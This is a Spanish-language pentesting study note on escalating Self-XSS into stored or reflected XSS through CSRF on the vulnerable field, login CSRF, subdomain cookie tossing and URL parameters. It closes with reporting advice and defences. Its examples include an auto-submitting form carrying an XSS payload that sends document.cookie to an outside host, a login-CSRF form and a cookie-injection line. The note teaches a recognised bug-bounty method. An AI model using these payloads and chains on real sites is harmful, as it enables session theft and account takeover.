---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - XSS
Descripción: "Un Self-XSS solo vale si consigues que el payload ejecute en la sesión de otra persona: login CSRF, cookie tossing y CSRF sobre el campo vulnerable"
Fecha de actualización: 2026-12-11
Nota previa: "[[12 - XSS vía postMessage]]"
Nota siguiente: "[[14 - Client-Side Path Traversal (CSPT)]]"
Area: "[[XSS Avanzado.base|XSS Avanzado]]"
---
<mark style="background: #ADCCFFA6;">Un `Self-XSS` es un XSS que solo ejecuta en la sesión de quien lo inyecta</mark>: un campo del perfil que solo tú ves, una preferencia privada, un nombre de dispositivo. Todos los programas de bug bounty lo rechazan por defecto, y tienen razón: un atacante que solo puede ejecutar JavaScript en su propio navegador no ha conseguido nada.

Pero esa evaluación tiene una condición implícita, y es donde está el trabajo: <mark style="background: #FFB86CA6;">la pregunta no es "¿ejecuta solo en mi sesión?", es "¿puedo conseguir que el payload esté presente cuando la víctima cargue la página?"</mark>. Si la respuesta es sí, deja de ser Self-XSS y pasa a ser un XSS almacenado de pleno derecho.

# Paso 0: comprobar que es Self-XSS de verdad

Antes de montar una cadena, descarta lo barato. Un porcentaje alto de los "Self-XSS" no lo son:

| Comprobación | Por qué |
| - | - |
| ¿El campo aparece en algún sitio **compartido**? | Perfil público, listado de admin, menciones, exportaciones, logs |
| ¿Lo ve el **soporte** o un administrador? | Entonces es [[06 - Blind XSS\|blind XSS]], que sí se paga |
| ¿Aparece en un **email** generado por la app? | Otra ruta de renderizado, otro público |
| ¿Se incluye en un **informe** o en un PDF? | Ídem |
| ¿Hay **multi-tenant**? | Un usuario del mismo tenant puede verlo |

<mark style="background: #FF5582A6;">Antes de reportar o descartar, recorre toda la aplicación buscando dónde más se pinta ese campo</mark> — es la metodología de "se guarda una vez, se renderiza en muchos sitios" de [[01 - XSS Almacenado]].

# Vector 1: CSRF sobre el campo vulnerable

El más limpio y el más desaprovechado. Si el endpoint que guarda el payload es vulnerable a [[01 - Fundamentos y defensas de CSRF|CSRF]] —sin token, token no validado, o `SameSite` permisivo—, entonces <mark style="background: #8000E1A6;">no necesitas que la víctima inyecte nada: lo inyectas tú **en su propia cuenta**</mark> y el payload ejecuta la próxima vez que ella abra esa página.

```html
<form action="https://target.htb/api/profile" method="POST" id="f">
  <input type="hidden" name="nickname" value="&lt;img src=x onerror=fetch('//x.yz/?c='+document.cookie)&gt;">
</form>
<script>f.submit()</script>
```

Deja de ser Self-XSS por completo: es un XSS almacenado en la cuenta de la víctima, con una precondición (visitar tu enlace) idéntica a la de cualquier reflejado. Comprobar el CSRF del endpoint de guardado es lo **primero** que hay que hacer ante un Self-XSS, y casi nadie lo hace.

# Vector 2: Login CSRF

Si el formulario de login no está protegido contra CSRF, puedes **autenticar a la víctima en tu cuenta** sin que lo note:

```html
<form action="https://target.htb/login" method="POST" id="f">
  <input type="hidden" name="username" value="atacante">
  <input type="hidden" name="password" value="Passw0rd!">
</form>
<script>f.submit()</script>
```

El payload ya está guardado en el perfil de **tu** cuenta, así que ejecuta en el navegador de la víctima. Lo que se consigue con eso, que es donde el razonamiento se suele quedar corto:

- <mark style="background: #FFB8EBA6;">Tienes ejecución de JavaScript en el origen objetivo, en el navegador de la víctima</mark>. Eso ya es el primitivo completo de [[00 - Introducción a la explotación XSS avanzada|la explotación avanzada]], aunque la sesión activa sea la tuya.
- Desde ahí puedes forzar un logout y presentar un login falso **en el dominio real** ([[10 - Phishing|phishing in-domain]]) para capturar sus credenciales — el ataque que ninguna señal visible delata.
- Puedes abusar del gestor de contraseñas para que rellene el formulario que inyectas, y leer los valores.
- Puedes [[15 - Persistencia post-XSS con Service Workers|registrar un Service Worker]], que sobrevive al cambio de sesión y te deja control del origen cuando ella vuelva a entrar en su cuenta.

> [!warning]+ `SameSite=Lax` limita mucho los dos vectores anteriores
> Los dos se basan en un `POST` cross-site con cookies, y <mark style="background: #FF5582A6;">`SameSite=Lax` —el valor por defecto en Chrome— no las envía en un `POST` cross-site</mark>. Antes de montar la cadena, comprueba el atributo `SameSite` de las cookies implicadas. Las salidas cuando es `Lax`: endpoints que aceptan `GET` (una navegación top-level por `GET` sí lleva cookies `Lax`), la ventana de dos minutos de `Lax+POST` en Chrome para cookies recién puestas, o un vector same-site como el siguiente. Detalle en [[05 - Bypass de SameSite y defensas de cabecera]].

# Vector 3: Cookie tossing

El que funciona cuando `SameSite` bloquea lo demás, porque es **same-site**. Requiere control sobre cualquier subdominio del objetivo: un [[00 - Fundamentos de Subdomain Takeover|subdomain takeover]], un XSS en un subdominio secundario, o un subdominio de usuarios.

Desde `sub.target.htb` puedes fijar una cookie con `Domain=.target.htb`, que el navegador enviará también a `target.htb`:

```javascript
document.cookie = "session=TU_SESION; domain=.target.htb; path=/; secure";
```

<mark style="background: #FFB86CA6;">El resultado es el mismo que el login CSRF, pero sin necesitar que el login sea vulnerable a CSRF y sin que `SameSite` estorbe</mark>, porque un subdominio es *same-site*.

El detalle que lo hace fiable: si la cookie legítima existe, puedes **ganarle** afinando el `Path`. Ante dos cookies con el mismo nombre, el navegador envía primero la de ruta más específica, así que `Path=/perfil` tiene prioridad sobre `Path=/` para esa ruta. La defensa contra esto es el prefijo <mark style="background: #FF5582A6;">`__Host-`</mark>, que prohíbe el atributo `Domain` y fuerza `Path=/` ([[11 - Robo de sesión]]).

# Vector 4: convertirlo en reflejado

Si el valor del campo también se puede pasar por **parámetro de URL** —habitual en formularios que preservan la entrada tras un error de validación, o en vistas previas—, el Self-XSS era en realidad un reflejado y la entrega es un enlace:

```text
https://target.htb/profile/edit?nickname=%22%3E%3Csvg+onload%3Dalert(1)%3E
```

Comprueba siempre si el formulario que almacena el payload acepta sus valores por `GET`.

# Lo que no funciona

<mark style="background: #8000E1A6;">Convencer a la víctima de que pegue algo en la consola de DevTools **no** es un escalado</mark>. Es la razón por la que los navegadores muestran la advertencia de autopegado y por la que todos los programas lo listan explícitamente como fuera de alcance. Igual que el clickjacking de un formulario que la víctima tiene que rellenar a mano: la cadena existe en teoría, pero ningún triador la acepta porque la interacción requerida es absurda.

# Reportar

> [!important]+ Qué tiene que contener el informe
> No reportes el Self-XSS a secas; <mark style="background: #FF5582A6;">reporta **la cadena**, con la primitiva de entrega demostrada</mark>:
> 1. El Self-XSS: campo, payload, captura de la ejecución.
> 2. El vector de entrega: el CSRF, el login CSRF o el cookie tossing, con su propia PoC funcionando.
> 3. Una PoC **unificada**: un solo HTML que, abierto por una víctima autenticada, produzca la ejecución.
> 4. El impacto final, no el `alert`: qué consigues con esa ejecución.
>
> Un Self-XSS suelto se cierra como `N/A` en minutos. La misma vulnerabilidad con el paso 3 hecho se tría como XSS almacenado.

# Defensa

La defensa correcta no es "no aceptar Self-XSS": es que no haya XSS. Pero las mitigaciones específicas de la cadena valen:

- **Token CSRF en todos los endpoints de escritura**, incluidos los que solo tocan datos propios del usuario.
- **Protección CSRF en el login** (sí, también en el login) y regeneración del identificador de sesión al autenticar.
- **`SameSite=Lax` o `Strict`** y prefijo <mark style="background: #FFB86CA6;">`__Host-`</mark> en la cookie de sesión, que cierra el cookie tossing.
- **Tratar los subdominios como no confiables**: no compartir cookies con `Domain=.target.htb` si se puede evitar.

El siguiente vector no inyecta en ningún campo: abusa de cómo el propio front-end construye las rutas de sus peticiones. [[14 - Client-Side Path Traversal (CSPT)]].

> [!info]+ Fuentes de referencia
> - [PortSwigger — Exploiting self-XSS con login CSRF](https://portswigger.net/web-security/cross-site-scripting/exploiting)
> - [MDN — `Set-Cookie`: prefijos de cookie](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie#cookie_prefixes) — por qué `__Host-` corta el tossing.
> - [RFC 6265bis — Cookies: HTTP State Management](https://datatracker.ietf.org/doc/html/draft-ietf-httpbis-rfc6265bis) — reglas de `Domain`, `Path` y orden de envío.
